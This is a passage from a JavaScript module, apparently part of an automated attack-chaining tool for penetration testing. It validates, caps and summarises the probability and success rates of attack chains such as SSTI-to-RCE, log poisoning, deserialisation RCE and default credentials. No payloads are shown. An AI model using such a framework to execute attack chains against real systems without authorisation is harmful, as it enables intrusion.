      }).catch(e => {
        clearTimeout(timer);
        resolve({ success: false, error: e.message });
      });
    });
  }

  /**
   * Valide et ajuste la probabilité d'une chaîne (conservative, FP < 5%)
   */
  validateChain(chain, findings) {
    if (!chain) return chain;

    // Si probabilité > 0.7, exiger des preuves explicites
    if (chain.probability > 0.7 && findings && findings.length > 0) {
      const evidenceCount = findings.filter(f =>
        chain.from.some(t => {
          const text = `${f.type || ''} ${f.title || ''} ${f.detail || ''}`.toLowerCase();
          return text.includes(t.toLowerCase());
        })
      ).length;

      if (evidenceCount < 1) {
        chain.probability = Math.min(chain.probability, 0.3);
        chain.warning = 'Adjusted down: insufficient direct evidence';
      } else if (evidenceCount === 1) {
        chain.probability = Math.min(chain.probability, 0.6);
        chain.warning = 'Adjusted down: limited evidence (1 finding)';
      }
    }

    // Plafonner les chaînes multi-hop
    if (chain.isMultiHop) {
      chain.probability = Math.min(chain.probability, 0.6);
    }

    // Les chaînes sans executor realiste sont plafonnées
    const customTypes = ['custom', 'log_poisoning', 'ssti_rce', 'cors_exploit', 'subdomain_takeover'];
    if (!chain.executorType || customTypes.includes(chain.executorType)) {
      chain.probability = Math.min(chain.probability, 0.4);
      chain.warning = 'Limited to analysis (no real executor)';
    }

    return chain;
  }

  /**
   * Filtre les chaînes exécutables (avec executor non-custom)
   */
  getExecutableChains() {
    const customTypes = ['custom', 'log_poisoning', 'ssti_rce', 'cors_exploit', 'subdomain_takeover',
                         'graphql_exploit', 'multi_hop', 'cloud_persist', 'deser_rce', 'default_creds'];
    return this.generatedChains.filter(c =>
      c.executorType && !customTypes.includes(c.executorType) &&
      c.probability >= this.config.minProbability
    ).map(c => this.validateChain({ ...c }, null));
  }

  /**
   * Valide toutes les chaînes générées
   */
  validateAllChains(findings) {
    for (const chain of this.generatedChains) {
      this.validateChain(chain, findings);
    }
    return this.generatedChains;
  }

  /**
   * Résumé détaillé des chaînes pour affichage
   */
  getChainsSummary() {
    const criticalChains = this.generatedChains.filter(c => c.impact === 'critical');
    const highChains = this.generatedChains.filter(c => c.impact === 'high');
    const executable = this.getExecutableChains();

    return {
      totalChains: this.generatedChains.length,
      criticalChains: criticalChains.length,
      highChains: highChains.length,
      topChains: this.getRecommendedChains(5).map(c => ({
        name: c.name,
        probability: c.probability,
        impact: c.impact,
        steps: c.steps.length,
        difficulty: c.difficulty,
        tools: c.tools
      })),
      bestChain: this.getRecommendedChains(1)[0]?.name || 'none',
      executionStats: {
        totalExecuted: this.metrics.totalChainsExecuted,
        successRate: this.metrics.totalChainsExecuted > 0
          ? (this.metrics.successfulChains / this.metrics.totalChainsExecuted * 100).toFixed(1) + '%'
          : '0%'
      }
    };
  }
}

module.exports = ChainBuilder;